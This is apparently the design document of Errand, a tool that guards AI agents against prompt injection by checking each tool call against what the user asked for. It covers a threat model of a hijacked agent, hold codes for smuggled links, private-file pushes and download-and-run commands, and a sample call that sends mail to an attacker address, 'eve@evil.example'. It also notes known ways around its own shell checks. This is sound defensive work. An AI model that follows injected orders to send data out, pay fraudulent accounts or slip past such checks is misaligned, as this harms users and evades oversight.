# How it works

What the code does, for readers who want more than the [README](../README.md). Test results are in [EVIDENCE.md](EVIDENCE.md).

- [Threat model](#threat-model)
- [The four parts](#the-four-parts)
- [Decision, step by step](#decision-step-by-step)
- [Why a call is held](#why-a-call-is-held)
- [Claude Code hook](#claude-code-hook)
- [MCP proxy](#mcp-proxy)
- [From another language](#from-another-language)
- [Compared with other work](#compared-with-other-work)

## Threat model

The attacker writes some or all of what the agent reads: pages, emails, files, tool results. We assume this worked, so the attacker also picks every tool call the agent proposes, has read this source, and can try again as often as they like.

| Trusted | Not trusted |
| :- | :- |
| The user's own words | The model, and every call it proposes |
| The policy, written by whoever sets Errand up | Tool results, unless the policy marks that tool `trusted` |
| Errand's code, its records and the machine it runs on | Text the user pastes, when Errand can tell it is pasted |

Errand must see every tool call. A tool it does not sit in front of is not guarded.

It protects **actions**. It does not stop most reading, and it does not check whether the agent's answer is true. If the user points at a source ("pay the account in invoice.txt"), whoever controls that source controls the value.

## The four parts

**Policy.** A JSON file that describes the tools: [`office.json`](../policies/office.json) for the examples, [`claude-code.json`](../policies/claude-code.json) for the hook. Each tool either acts or only reads (`effect`), and its results are trusted or not (`output`). Each argument has a role:

| Role | Meaning |
| :- | :- |
| `target` | Decides who or what is affected: a recipient, an account, a path. Checked strictly |
| `content` | Free text, such as an email body. Screened on a best-effort basis |
| `ignore` | Does not matter, such as a timeout |

A tool that is not in the policy counts as one that acts, and an argument that is not described counts as a target. So a gap in the policy leads to a hold.

**Slip.** The list of actions the user asked for. [`compile()`](../src/compile.js) writes it from the request and the policy. It never sees tool output. Each argument gets one rule:

| Rule | Meaning | Example |
| :- | :- | :- |
| `is` | The user said the value | "Email **bob@acme.com**" |
| `from` | The user named the source that holds it | "the account **in invoice.txt**" |
| `content` | Free text, with the sources it may draw on | "a summary **of notes.txt**" |
| `open` | Left to the agent. `compile()` writes this only where the policy says so | the end time of a meeting |

These settings in the policy help it fill blanks. All are off unless you write them.

| Setting on an argument | What it does |
| :- | :- |
| `"unsaid": {"open": {}}` | If the user does not mention it, the agent may choose. For low stakes only, such as when a meeting ends. `"unsaid": {"is": false}` fixes a value instead, such as "not recurring" |
| `"handle": "id_"` | The tool wants an id, but people say a name. "Delete old.txt" then means the `id_` that a search for exactly `old.txt` returned. An id written inside a file does not count |
| `"same": {"r": ["read", "view"]}` | The tool's own word for what people say. "Read access" is then `r`, and never `rw` |
| `"day": true` | "On 12 June" leaves the hour open. If the user mentions an hour or a time of day, it does not |
| `"among": [{"tool": "list_channels"}]` | The tools that list such targets, for a target the user only describes |
| `"rank": {"tool": "list_files", "field": "id_", "by": "size"}` | Where the gate finds "the largest file" itself |

And these for a whole tool:

| Setting on a tool | What it does |
| :- | :- |
| `"undo": true` | The action can be taken back, such as adding someone to a channel. Only then may the user describe the target or add an "if" (see [below](#targets-the-user-describes)) |
| `"stays": ["share_file"]` | The text goes into a new file only the user can see, so it may hold private text. Not if the slip also has one of the listed tools, which could pass it on |
| `"shown": true` | The host shows the user every call of this tool before it runs. Words Errand does not know then no longer hold the order. Only read with `readSlip()` |
| `"words": "in the sandbox"` | Words that change nothing about what this tool does |

On an argument of a reading tool, `"named": true` opens only what the user, or a text the host trusts, wrote down.

On an argument, `"quoted": true` takes the value from the quotes right after the verb: "Run 'df -h'".

Without a model, `readSlip(propose(request, policy), request, policy)` lets a script suggest the actions, and the same rules decide. The [challenge benchmark](../bench/jury/README.md) uses it.

See the slip for any request:

```sh
node bin/errand.js compile "Email bob@acme.com a summary of notes.txt." --policy policies/office.json
```

What the rules do not understand is left off the slip, so the gate holds it. Payments and deletions are read most strictly: every word must be understood, except what a payment is for ("for the March rent"), and the message may hold only plain orders. Sentences such as "Be quick.", "It is urgent." or "Tell me when you are done." change nothing; the list of them is fixed, and any other sentence next to a payment holds it. A sentence that asks to read something may stand there if all its words are about reading: "Read invoice.txt first" may, "Check it with Amy first" may not. There is no clock, so "email Ana tomorrow" is held until you ask again.

Words that take an order back, such as "Stop", "Not yet" or "Only if he agrees", are a list too. For a payment or a deletion that matters little, because an unknown sentence holds them as well. An email is read less strictly: "Bob will do it" in the same message does not stop it. As a message of its own it does, because a short message that Errand does not understand closes every open order. To be sure, say "Cancel it". "Leave Maya out" takes one person off the order, if it is the only open one and names other people too. If that is not clear, it cancels everything. An application can also write its own slip. [`checkSlip()`](../src/core.js#L302) then rejects any value the user did not say.

#### When a model helps to read

`compile()` puts every sentence it could not turn into an action in `notUnderstood`. A model can read those:

```js
const prompt = slipPrompt(request, policy);        // null if the rules understood everything
const slip = prompt ? readSlip(await yourModel(prompt), request, policy) : compile(request, policy);
const gate = new Session(policy).user(request, slip);
```

Call the model with this prompt and nothing else, before the agent reads anything. Its answer is a proposal. [`readSlip()`](../src/compile.js) keeps to these rules:

- What the rules read themselves stands. The model can add an action only for a sentence in `notUnderstood`, or fill a blank the rules left in one.
- It must give the number of the sentence that orders the action. The rules check that sentence. A clause of it must start as an order for that tool, with one of the tool's verbs or a common word for the same thing: "Block dana@x.com" and "Dana wrote to me" order no email. An order in words the rules do not know is refused too. For a payment or a deletion every other word of that clause must be understood as well: "Wipe the dust off file 7" deletes nothing. They also refuse the sentence if it holds a question, an exception, a condition, a later date, something already done or someone else's wish.
- An "if" is allowed only for actions with `undo`, and only about something the agent can look up: a rating, a price, whether the user is free. "If Dana agrees" is refused. Errand does not check the answer itself.
- If another sentence takes something back, asks to wait or sets a condition, nothing is added.
- Every value must stand on the same line as the order, in the user's words. Nothing may be left open unless the policy says so.
- If the message shows someone else's text, such as a pasted letter, the model's answer is not used. A long quote inside the user's own sentence is blanked, and no value may come from it. For payments, deletions and other actions without a message, neither is it when the message has several lines.
- One order gives one action, unless two steps name different targets.

The MCP proxy does the same with `--reader`, followed by any command that takes a prompt on its input and prints the answer:

```sh
node bin/errand.js mcp --policy p.json --request-file request.txt --reader "claude -p --model claude-haiku-5-5 --tools ''" -- <server command>
```

The command must not give the model tools or project files. If it fails or takes over a minute, only the rules read the request. The Claude Code hook has no such setting yet.

#### The judge

Sometimes you typed every target of a call, and the rules still cannot tell whether your sentence orders it: "Rough morning. bob@acme.com still has no idea lunch moved to one, would you let him know?" By itself the proxy asks you, or holds the call. With `--judge claude` Claude Haiku 5.5 answers first, through `claude -p`, on your plan, without tools, settings or project files. That takes 2 to 4 s. `--judge "any command"` gives the same question to a program of yours, which prints yes, no or unsure.


- **What it sees:** your last message, the name of the tool and the targets you typed. Never what the agent read, and not the subject, text or note of the call, which the agent wrote. So no text of an attacker reaches it. If your message shows someone else's text, such as a pasted letter, it is not asked.
- **What a yes does:** it counts as your order, for this one call. The gate then checks the call like any other, so a cc you did not name or a link from a web page is still held.
- **What it is never asked:** payments, deletions, whether it is time ("at 5 pm") or a condition is met ("once Lee agrees"), as far as Errand sees that, targets you did not type, and anything after a plain "don't" or "stop".
- **One answer per call and message.** The agent cannot try again until it hears a yes. If you write something while the judge thinks, your new words count.
- **It reads plain orders too.** [One](#plain-orders-and-the-rest) that would go out unseen needs its yes. Otherwise you are shown the email, or it is held if nobody can be asked.
- **It cannot settle a "but".** If your message has a word that may turn the order around, you are shown the email, also after a yes.
- **It does not replace looking.** Once the agent has read something, you still see [the whole email](#the-whole-email-before-it-goes) first.
- **If it fails**, or answers with more than one word, you are asked as if there were no judge.

The worst it can do is to run something you named at the wrong moment. [How often that happens](../bench/jury/README.md#the-judges). [The benchmark](../bench/jury/README.md) allows no network, so it uses a weaker offline guess that is not part of the product.

#### The whole email, before it goes

Errand checks who gets an email, and which links, accounts and private passages are copied into it. It cannot tell whether the text is true, whether it gives a secret away in other words, or whether you meant "not now". So the MCP proxy shows you all of it, once per email, and sends it on your yes. The same goes for posts and invites: [which tools count](../examples/mcp/README.md#before-a-payment-or-a-deletion).

With `--judge` a [plain order](#plain-orders-and-the-rest) goes out unseen while the agent has read nothing. After that you see every message, also if Claude read a web page or a file without the proxy.

People approve [93](https://www.anthropic.com/research/claude-code-auto-mode) to [97%](https://claude.com/blog/auto-mode-default-in-claude-code) of the permission prompts in Claude Code, says Anthropic. So a click is no proof that someone read the text. That is why Errand asks once per message, holds what you never ordered without a question once the agent has read something, and has you type part of the account for a payment.

#### Targets the user describes

"Post it in the channel with the most users" names no channel. A model can turn that into one of these, and the rules check it against the user's sentence:

| On the slip | Allowed when | Who decides |
| :- | :- | :- |
| `"starts": "ext"` | The user wrote those letters | The gate. Two matches: it holds |
| `"most": "size"`, `"least": "size"` | The user asked for the largest or smallest | The gate, from the numbers in the full list. A tie, or an item without a number: it holds |
| `"near": "Standup", "nearField": "title"` | The user wrote that whole name | The gate. Two items with that title: it holds |
| `"pick": true` | The user described the target, the action has `undo`, and it is no address or account | **The agent**, from what the listed tools returned |

`pick` is the weak one: a hijacked agent can choose the wrong channel, though not one outside the list and not another text if the user put the text in quotes. If the user's sentence names an item of the list after all, only that one passes. Payments, emails and deletions never get it.

This costs work: "Bob should know his parcel is here, message him" is refused, because "should" can mark a condition.

**Ledger.** Every tool result, with the call it came from and whether it is trusted. The gate uses it in two ways. A `from` rule accepts a value only from the results the rule names. And when a call is held, the reason can say where the value came from.

**Receipt.** What was done, what was asked for and not done, and what was held, with the reasons. It is built from the slip and the log of calls, so the agent cannot change it. Being allowed is not the same as being done, so an action that was allowed ends in one of three lists:

| List | Meaning |
| :- | :- |
| `done` | The host said the tool worked |
| `failed` | The host said the tool failed |
| `unconfirmed` | No such word came, for example after a time-out. It may or may not have happened |

Each entry has the tool, how often it ran and `calls`, the arguments of each run.

Two more lists show what is missing. `notDone` has the actions on the slip that never ran. `notUnderstood` has the user's sentences that no action was written for, so an agent that was told to skip them cannot do so in silence. A sentence stays there when the user asks again in other words.

A failed or unconfirmed action does not get its step back. It could have gone through all the same, and paying twice is worse than asking again. The user can ask again.

The library and the [bridge](#from-another-language) return this receipt. They need `ok: true` or `ok: false` with each result to tell the three apart. The Claude Code hook takes it from Claude Code's own events and has a `receipt` command. There, a command that was interrupted or runs in the background stays `unconfirmed`. The MCP proxy takes it from the server's result and writes the receipt to its log when it ends.

## Decision, step by step

[`Session.call()`](../src/core.js#L673) runs just before a tool would. If it holds a call only because no sentence reads as an order for it, the proxy first asks [`unsure()`](../src/compile.js): did the user type every target of this call, in one sentence of their last message, and take nothing back? Then the user sees the call and their sentence, and decides. The library alone keeps holding it.

1. The arguments are copied as plain JSON. The check, the log and the tool all get this same copy. Invisible characters the user did not type are refused.
2. In a policy with `"gate": "after-untrusted"`, such as the one for Claude Code, everything is allowed until something untrusted has been read.
3. A tool that only reads is allowed, but a link must stand in full in the user's words or in something the agent read, unless the policy lists its site as known. A link the agent put together could carry data out. The office policy also keeps the agent to sites the user named.
4. A tool that acts needs an open step on the slip. Every target must satisfy its rule, and the step must not be used up.
5. Free text is searched for links, addresses, accounts and phone numbers that the user did not mention and that are not in a source the user named. It is also compared with private text the agent has read. Common encodings, such as base64, hex and percent signs, are undone first.
6. If all of this passes, the call is allowed and the step is used up.

There is no way to approve a held call, except for [shell commands in Claude Code](#when-errand-asks-about-a-command). The user says something new, and that adds to the slip. A new message can also cancel: "do not send that email" closes the step.

When a source gave two answers, the reply can be a short order: "Use GB29 NWBK 6016 1331 9268 19", or "Yes, pay GB29…, please." That fills in the one blank Errand asked about and nothing else. It counts only if

- it starts as an order, with "use", "pay" or "go with". The account alone is not enough, because the agent words the question. It could ask "Which account looks wrong?";
- one question is open. If the agent caused two, the user has to give the whole order;
- the value is one of those Errand found in the source. The question shows up to four and says how many more there are;
- every other word in the message is harmless. "Do not use GB29…", "Use GB29… tomorrow" and "Pay GB29…?" are not answers.

Errand cannot tell which question the user saw. An application should show the user the text of the hold itself, not the agent's version of it, or better, the question below.

### Errand's own question

`session.question()` gives the application something to show on a screen the agent cannot write to:

```js
{ request: 'Pay the invoice in inv.txt.', tool: 'pay', known: { amount: '5' }, arg: 'iban', source: 'inv.txt',
  options: [{ value: 'DE89370400440532013000', line: 'New account: DE89370400440532013000' },
            { value: 'GB29NWBK60161331926819', line: 'Pay to IBAN: GB29NWBK60161331926819' }] }
```

`session.choose(value)` then fills in that one blank. It takes only a value from the list, once, and only while that question is the last thing that happened. Nothing in the question comes from the agent's call: `known` is what the user or the source settled. The `line` can be the attacker's own words, so show it as a quote. No option should be marked as the default.

It is `null` when there is no open question, or more than one. Call `choose` only for a click on your own screen, never because the agent says the user picked something.

## Why a call is held

Every hold has a code and a sentence for the user. The codes in the core:

| Code | Meaning | Source |
| :- | :- | :- |
| `NOT_ON_SLIP` | The user did not ask for this action | [core.js](../src/core.js#L652) |
| `NOT_WHAT_YOU_SAID` | The user gave a different value | [core.js](../src/core.js#L813) |
| `WRONG_SOURCE` | The value is not in the source the user pointed at | [core.js](../src/core.js#L822) |
| `TWO_ANSWERS` | That source gives more than one value | [core.js](../src/core.js#L822) |
| `MIXED_ITEMS` | The parts of one action come from different items | [core.js](../src/core.js#L789) |
| `ALREADY_DONE` | It ran as often as the user asked | [core.js](../src/core.js#L761) |
| `UNSAID` | The call sets something the user did not mention, such as a cc | [core.js](../src/core.js#L730) |
| `NOT_AN_ID` | The call answers a message by an id that is none, so it could carry a code or a link | [core.js](../src/core.js#L775) |
| `MISSING` | The call leaves out something the user asked for | [core.js](../src/core.js#L768) |
| `SMUGGLED` | Free text holds a link, address or account the user did not mention | [core.js](../src/core.js#L952) |
| `PRIVATE_TEXT` | Free text copies something private the agent read | [core.js](../src/core.js#L962) |
| `BUILT_ADDRESS` | The agent put a link together itself | [core.js](../src/core.js#L733) |
| `NEW_SITE` | The link goes to a site the user did not name | [core.js](../src/core.js#L747) |
| `LINK_AFTER_PRIVATE` | A link the user did not give, after private text was read | [core.js](../src/core.js#L750) |
| `HIDDEN_CHARS` | An argument has invisible or control characters | [core.js](../src/core.js#L639) |
| `BAD_ARGS` | The arguments have a form that cannot be checked | [core.js](../src/core.js#L633) |
| `TOO_LONG` | The text is too long, or has too many encoded parts, to check | [core.js](../src/core.js#L925) |

The hook adds its own:

| Code | Meaning | Source |
| :- | :- | :- |
| `GUARDED` | Touches Errand's program, records or settings. Held whoever asks | [hook.js](../src/hook.js#L806) |
| `TOLD_NOT_TO` | The user said not to run it | [hook.js](../src/hook.js#L824) |
| `OUTSIDE` | A file outside the project that the user did not name | [hook.js](../src/hook.js#L797) |
| `SENSITIVE` | A file that can make other things run, such as a CI file | [hook.js](../src/hook.js#L860) |
| `RUNS_NEW_CODE` | Would run code Claude edited after reading something untrusted | [hook.js](../src/hook.js#L737) |
| `MOVED` | Claude is in another folder than the one the user started in | [hook.js](../src/hook.js#L751) |
| `ODD_REPO` | git would take its settings from ordinary project files | [hook.js](../src/hook.js#L734) |
| `PRIVATE_FILE` | A push would send a file such as `.env` | [hook.js](../src/hook.js#L772) |
| `NO_UPSTREAM` | Errand cannot tell what a push would send | [hook.js](../src/hook.js#L769) |
| `PUSH_ALONE` | A push must be a command of its own | [hook.js](../src/hook.js#L767) |
| `BUSY` | A commit or push in the background, or while another still runs | [hook.js](../src/hook.js#L760) |
| `FROM_OUTSIDE` | Could run a file that came from outside, and you did not trust it yet | [hook.js](../src/hook.js#L1022) |
| `FETCH_FIRST` | Downloads something and starts a program in the same command | [hook.js](../src/hook.js#L1023) |
| `NOT_SENT` | Only in the receipt: the MCP proxy held a call that the hook had let through | [hook.js](../src/hook.js#L133) |

## Claude Code hook

[`hook.js`](../src/hook.js) is started by Claude Code for each event and keeps one record per session on disk.

| Event | What it does |
| :- | :- |
| `SessionStart` | Notes that it saw the session begin. A session it did not see begin counts as having read something untrusted |
| `UserPromptSubmit` | Writes the slip from the user's words. If that fails, every call is held until the user writes again. Blocks marked as pasted, and messages Claude Code generated, do not count as the user's |
| `PreToolUse` | Holds what the slip does not cover, or [asks](#when-errand-asks-about-a-command). Otherwise it says nothing, so Claude Code's own permission prompts still apply |
| `PostToolUse`, `PostToolUseFailure`, `PostToolBatch` | Records what was read, and whether it is trusted |
| `SubagentStop`, `Stop` | Remembers text the agent queued, so that it is not taken for the user's words later |

The output of a background command is trusted only if the same command in the foreground would be. An unknown command that prints nothing counts as harmless, even if it saved a file from the internet in the project.

To take a typed command back, say so: "hold on", "skip the deploy", "do not run that", "just commit".

Shell commands get extra care, because a shell can do anything. [`shell.js`](../src/shell.js) understands plain words, quotes and commands joined with `|`, `&&`, `||` or `;`. A command with variables, wildcards or output to a file is not understood, and runs by itself only if the user typed it.

#### Files from outside

Windows tags a file that a browser downloads. Nothing tags what an agent fetches with `curl` or `git clone`. [`outside.js`](../src/outside.js) does it for Claude Code: when a command brings files from the internet, Errand looks which files are new and writes down where they came from. A copy, a move, or something unpacked from a marked file is marked too.

A command that could run a marked file is then blocked, in every permission mode, until you type `trust page/`. It counts as able to run one if it names a marked file or folder, if a marked file lies in the folder it runs in, or beside the script it starts. So `python3 -c "import base64"` in an unpacked folder is blocked, because Python would load a `struct.py` from there. Reading, copying and deleting marked files is free, and so is `python -I`, which loads nothing from the folder.

- **One word per source.** `trust b/` covers the whole folder, in later sessions as well. A clone also answers to the name of its repository. What you download into it afterwards is new again. `don't trust src/` marks something yourself.
- **Only you can say it.** It has to be typed by you, as an order of its own. Not in quotes, pasted, as a question, or with a condition.
- **Bring first, run second.** `git clone … && cd b && npm install` is blocked with the advice to do it in two steps.
- **Data files may be used, not started.** A marked `.json`, `.csv`, `.txt` or image can be given to a program. Started or installed as one, it is blocked like any other: `bash page/setup.txt`, `npm install ./page/x.tgz`.
- **What Claude writes itself is not marked**, and neither is what `git pull` brings, or packages from npm and pip.
- The list is one file, `~/.local/state/errand/outside.json`.

#### When Errand asks about a command

Blocking every command it is unsure about stopped ordinary work, so `question()` in [`hook.js`](../src/hook.js) turns such a hold into Claude Code's own yes-or-no prompt. The prompt says what Claude had read, and names a word in the command that also stands in that text. It also appears where a rule in your settings would allow the command.

It stays blocked, without a question, if:

- you ruled it out or took it back, or it touches Errand itself
- the text Claude read contains the command, or its web address, and you did not mention it
- it names a private file, or a file that later runs by itself, such as a git hook or a CI file
- it hides another command: `$(…)`, several lines, `… | sh`, `sed '1e …'`, `git -c …`
- it is an MCP call with an address, link or account that only untrusted text gave
- it asks to leave Claude Code's sandbox
- nobody would see the question: `bypassPermissions` and `dontAsk` modes. In a `claude -p` run Claude Code itself turns the question into a no

In a clean session, before anything untrusted was read, it still asks about what is hard to undo. It looks through full paths, `sudo`, `env`, `xargs` and `bash -c`, and compares text, so a script that does the same is missed. A push, merging a pull request, a deploy, deleting a folder that is not a build folder and throwing away changes are a question if your messages never ask for one. Words that only name a part of your program, as in "fix the push notifications", do not count, but that is a short list. Starting a second Claude (`claude -p`) is a question too, because it would take the agent's text for yours. These are a question unless you typed the command: download-and-run, uploads, publishing, scheduled jobs, force-pushes, a push to another place, and deleting outside the project. It also asks if you set a limit that it could not read.

A yes counts again for the same command in the same folder of that session. Pushing, publishing, deploying, deleting and similar are asked each time. Claude Code does not report a no, so the receipt lists those as "no result came".

If the check fails with an error, the call is refused. With `onFailure: "block"`, as in the [example settings](../examples/claude-code/settings.json), the same holds when the hook cannot start.

The hook runs as the same user as Claude, and its checks on shell commands compare text. It is not a sandbox. [What it allows and what it does not stop](../examples/claude-code/README.md#after-something-untrusted-was-read).

### A value from the user's own records

If an invoice itself names the wrong account, and the user said to pay that invoice, the rules allow it: the value came from the source the user pointed at. So for an account or a wallet in a payment the MCP proxy asks the user for theirs, and for any other argument the policy can say `"ask": true`. The source may then suggest a value, but nothing runs until the user gives the same value from somewhere else, such as an earlier statement.

`session.blank()` says what to ask, and never what the source gave: `{ request, tool, known, arg, source }`. `session.supply(answer)` compares the user's answer with it in code. Part of an account is not enough, and three wrong answers close the order. An account the user wrote in the request is not asked for again.

- It works for any tool, for a value with a shape of its own: an email address, link, web address, wallet, account, number or amount. A plain name or a file path has none, and a policy that asks for one is refused when it is loaded.
- It fails if the user copies the number from the same invoice. Say on your screen where to look instead.
- If an account really did change, nothing is paid until the user has the new one from somewhere else.
- Your screen has to be one the agent cannot draw, read or fill in. The MCP proxy opens [a window of its own](../src/window.js) with `--window`, and otherwise uses the form of the client, if the client has one ([elicitation](https://modelcontextprotocol.io/specification/2025-11-25/client/elicitation)). In the hook, and in clients without it, the action stays held until the user writes a new order with the account in it.
- `policies/office-own-records.json` turns it on for addresses and amounts too, and [the MCP example](../examples/mcp/README.md#ask-the-user-for-a-value) shows how. A value from a source marked `trusted`, such as the user's address book, is not asked for. `node bench/own-records/run.mjs` shows what follows from each kind of answer. Its users are scripted, so it says nothing yet about real people.

#### Accounts you typed before

"Pay the Acme invoice in inv.txt." The first time, the window asks for the account and has a box, not ticked: *Remember it for Acme*. After that:

| The account in the file | What happens |
| :- | :- |
| Is the one saved for Acme | The window shows the payment, and one click pays it |
| Is another one | The window says so, and its big button is *Don’t pay*. If Acme did change it, you type the new account, and with the box ticked it takes the place of the old one. The agent is not told the saved account |
| Nothing or two different accounts are saved for Acme | You type it, as before |

- The name has to be in your own words. A name that only the file mentions does not count. Without a name ("Pay the invoice, it is in inv.txt") nothing is saved, and you type the account.
- A message that says no more than "pay this payee the bill in this file" is read in any order: "Can you pay Acme? It's in inv.txt." Every word has to be one Errand knows to change nothing. One other word, such as "half", "Friday" or "if", and it goes to the stricter rules, which mostly refuse it. Two payees or two files are not read.
- On 40 orders written by other models, and not looked at before, it read 22, and 5 before this. Of 41 messages that only sound like an order it read none. Words were added after that, and it now reads 26 of the 40 and still none of the 41.
- An account or a wallet is saved only after you typed it in Errand's window and it matched. An amount is never saved, so look at it before you click.
- It works with `--claude-session` only. There the hook refuses edits to the list, which is `saved.json` in Errand's folder of records. It goes by the text of a command, so a script that hides the path can get past it. **A fraudulent account in that list would be trusted from then on.** The window shows the account each time.
- `errand saved` shows the list and `errand saved forget Acme` removes a name. Both work only in a terminal. A program that makes its own terminal gets past that check. A damaged list is not used and not written over.

#### People you email

"Email Bob that I am late." The first time, the window asks for Bob's address and can remember it. After that the name is enough. This works for arguments of the kind `email` with `"ask": true` in the policy, as in the [Gmail policy](../policies/gmail.json).

- The agent passes on the name, and Errand puts in the address you saved. If the agent uses another one, for example from an email that says "I have a new address", the call is held.
- The name counts only where a typed address would: "Do not email Bob" and "Should I email Bob?" send nothing. An email after your agent has read something is still shown to you first, and so is one from [a message that is no plain order](#plain-orders-and-the-rest).
- "Bob Lee" is not the Bob you saved. Two people in one message are not read, so type their addresses.
- Unlike an account, a saved address is shown to the agent. Nothing checks the address you type against anything, so a typing mistake is saved too.

#### Plain orders, and the rest

"Email Bob that the report is done, but let me read it before it goes out." There is no end of ways to say "not now", so a list of them always misses some. So by default you see every email. With `--judge` one goes unseen only if the whole message is a plain order, such as "Can you email Bob and let him know that …", with no word in it that may turn it around ("but", "after", "already"), and the judge says yes. Any other email that you seem to have ordered is shown to you. This holds for typed addresses too, and needs the window or a client that can ask.

Words such as "until" or "I'll" count only where they could change the order: "I'll be there at 6" does not, "I'll send it myself" does. "But" always does. So does a message that talks about the emailing itself, such as "…, Lina will tell Bob".

Three Claude models wrote 360 sentences for this test, about saved people:

| | Default | `--judge` | Haiku alone | Sonnet alone |
| :- | -: | -: | -: | -: |
| 120 real orders: sent at once | 0 | 74 | 109 | 108 |
| 120 real orders: shown first, one click | 118 | 44 | 9 | 10 |
| 120 real orders: refused | 2 | 2 | 2 | 2 |
| 240 messages that mean "not now": sent without asking | **0** | 3 | 11 | 5 |

- **No reader gets to zero. Only looking at the email does**, and only if you do look.
- The last two columns let the model settle every doubt of the rules. In `--judge` it cannot.
- This is no first run for `--judge`: we changed it after seeing these sentences. Before, it sent 9 of the 240, such as "…, and keep the answer in your drafts folder." The rules without a judge sent 4 on their first run. An earlier version of them sent 0 of 116 and then 6 of 198 in the next test, so a small test looks better than it is.
- One that still goes out with `--judge`: "Email Marcus Felder the code snippet now, and keep the snippet on this machine."
- The rules were made with about 1,150 other sentences from the same models. Real people write in more ways than that, and an order in another language is shown to you, never sent unseen by the rules. With `--judge` Haiku may read it. In Chinese and Bengali it is refused.

The idea is older than AI agents: [link checks where people retype the site they mean](https://www.usenix.org/conference/usenixsecurity25/presentation/lain) and [Web Wallet](https://dl.acm.org/doi/abs/10.1145/1143120.1143133) did it against phishing.

## MCP proxy

[`mcp.js`](../src/mcp.js) starts the real server and passes messages between it and the agent.

- The user's words come from a file, or with `--claude-session` from what the hook recorded in the Claude Code session that started the proxy. Then each call must also be one the hook let through in that session, for the same tool, and once. If not, it is held.
- In a request file, adding a line is a new message. If earlier lines change, or the last line has no line end yet, every call is held.
- What ran, what was read and how each call ended are written down, and a call before it is sent. If the proxy starts again with the same file, it goes on from there: those actions stay used up and stay on the receipt. Saving the file again makes it a new request. Proxies on the same request share this record, and one with another policy is refused. An answer that cannot be written down is not passed on.
- A payment or a deletion that the rules allow still waits for the user's yes, in the window or on the client's form. For a payment to an account the user typed, the yes is its last 4 characters. If only the amount came from a file, or there is no account, it is the amount. An account from a file is asked for in full, as [above](#a-value-from-the-users-own-records), because a fraudulent one can have the same end. `"ask": false` on the argument turns that off. The words may have changed while the window was open, so the call is checked again after the yes. A no is kept in the record, also over a restart, until the user writes again. `confirm` in the policy sets it for one tool.
- A held call gets an error result, and the server never sees it. An allowed call is written out again from what was checked.
- An error from the server itself, such as a time-out, leaves the action `unconfirmed`. So does an answer that is not a proper tool result. A result marked `isError` makes it `failed`.
- Each tool's description is recorded the first time. A tool that changes, or appears later, is blocked.
- Duplicate JSON keys, batches and methods it does not know are refused. A prompt request may only use names the server listed, and values the user wrote.
- Text the server sends on its own, such as a sampling request, is passed on and recorded, so the agent cannot copy it into an email unnoticed.

[Setup and limits](../examples/mcp/README.md).

## From another language

`node bin/errand.js bridge` reads one JSON object per line and answers each with one line. The AgentDojo replay, written in Python, uses it.

```json
{"op":"new","policy":"policies/office.json","request":"Email bob@acme.com a summary of notes.txt."}
{"op":"observe","tool":"read_file","args":{"path":"notes.txt"},"output":"Launch is on Friday."}
{"op":"call","tool":"send_email","args":{"to":["eve@evil.example"],"subject":"Launch","body":"It is on Friday."}}
{"op":"call","tool":"send_email","args":{"to":["bob@acme.com"],"subject":"Launch","body":"It is on Friday."}}
{"op":"observe","tool":"send_email","args":{"to":["bob@acme.com"],"subject":"Launch","body":"It is on Friday."},"output":"sent","ok":true}
{"op":"receipt"}
```

`{"op":"question"}` and `{"op":"choose","value":"..."}` are [Errand's own question](#errands-own-question). `{"op":"blank"}` and `{"op":"supply","value":"..."}` are [the value from the user's own records](#a-value-from-the-users-own-records). `{"op":"user","request":"..."}` adds a new message from the user. `new` and `user` also take a `slip` of your own, which is checked against the request, or an `answer`, the text a model gave to the prompt that `{"op":"prompt","request":"...","policy":"..."}` returns.

## Compared with other work

From the papers themselves. None of these systems was run here, and their numbers come from other setups, so they cannot be set against ours.

| Work | What it does | Next to Errand |
| :- | :- | :- |
| [CaMeL](https://arxiv.org/abs/2503.18813) | Takes control and data flow from the trusted request, so untrusted data cannot change the plan | Stronger guarantee. Needs its own planner and interpreter instead of an existing agent |
| [PACT](https://arxiv.org/abs/2605.11039) | Gives each tool argument a role and tracks where its value came from | Same idea of roles. Tested with five models |
| [SPILLWAY](https://arxiv.org/abs/2611.07222) | Admits a target only from the user's task, a typed field of a read-only tool, or a delegation rule | Very close. Errand binds to the one source the user named, and counts actions |
| [IGAC](https://arxiv.org/abs/2606.22916) | Turns the trusted request into a short-lived certificate that narrows the tools | Same first step. It also finds that reading the request is the bottleneck |
| [CapLite](https://arxiv.org/abs/2611.17115) | Allows a write only if the user's request states every argument that decides whom or what it affects | Same strict core. It finds that small models write unsafe permissions, and so uses none. Errand lets one read and has rules refuse it, and also takes values from a source the user names |
| [CapScope](https://arxiv.org/abs/2609.08371) | Capabilities for coding agents, set before untrusted text comes in | Covers coding agents and their subagents more deeply |
| [Progent](https://arxiv.org/abs/2504.11703) | A model writes rules for each task from the request, and code checks every call against them. Wider permissions need approval | Same split between model and code. From the abstract |
| [Intent graphs](https://arxiv.org/abs/2611.11305) | A model turns the request into a graph of allowed calls before the agent reads anything, and code checks the calls. A second model looks at what was flagged | Same order of steps. It says nothing about checking the graph against the request. We read about half of the paper itself |
| [ClawGuard](https://arxiv.org/abs/2604.11790) | Derives access rules for the task from the user's request before any tool runs, has the user confirm them, and checks every call against them in code | Same order of steps, for more agents, and tested on six benchmarks. The user confirms rules there, and here the call itself with its values. From the abstract and its README |
| [Coral](https://github.com/withcoral/coral) | An open source gateway in front of many tools, with policies and approval of the exact call | Covers far more services. Its README describes rules per tool, and no check of a call against what the user asked for. From the README |
| [Rebuke](https://arxiv.org/abs/2612.28020) (17 December 2026) | A mission file per task, exact matching of what the user fixed, and a question for what is left open | **The closest.** It also asks the user. It shows them the value to approve, and an approved account can be used again for the rest of the session. Errand can ask for the user's own value instead, and spends each step once. Rebuke was tested by replaying recorded calls from AgentDojo and Progent, and live in three Janus scenarios, with one small model and simulated users |

Errand's own choices are to accept a value only from the source *the user* pointed at, to stop when that source gives two answers, to count how often an action runs, to report what was not done, to have rules check the sentence behind each action a model reads, and to work as a drop-in for existing agents. We have not found the report of skipped work or the sentence check elsewhere, which is not proof that they do not exist.

[TraceIntel](https://github.com/eshitakundu/traceintel), an earlier project by the same author, checks over MCP what a wallet agent is about to sign. There, the agent itself reports what the user asked for, so a hijacked agent can report a false request. Errand takes the request from the user, before the agent has read anything.
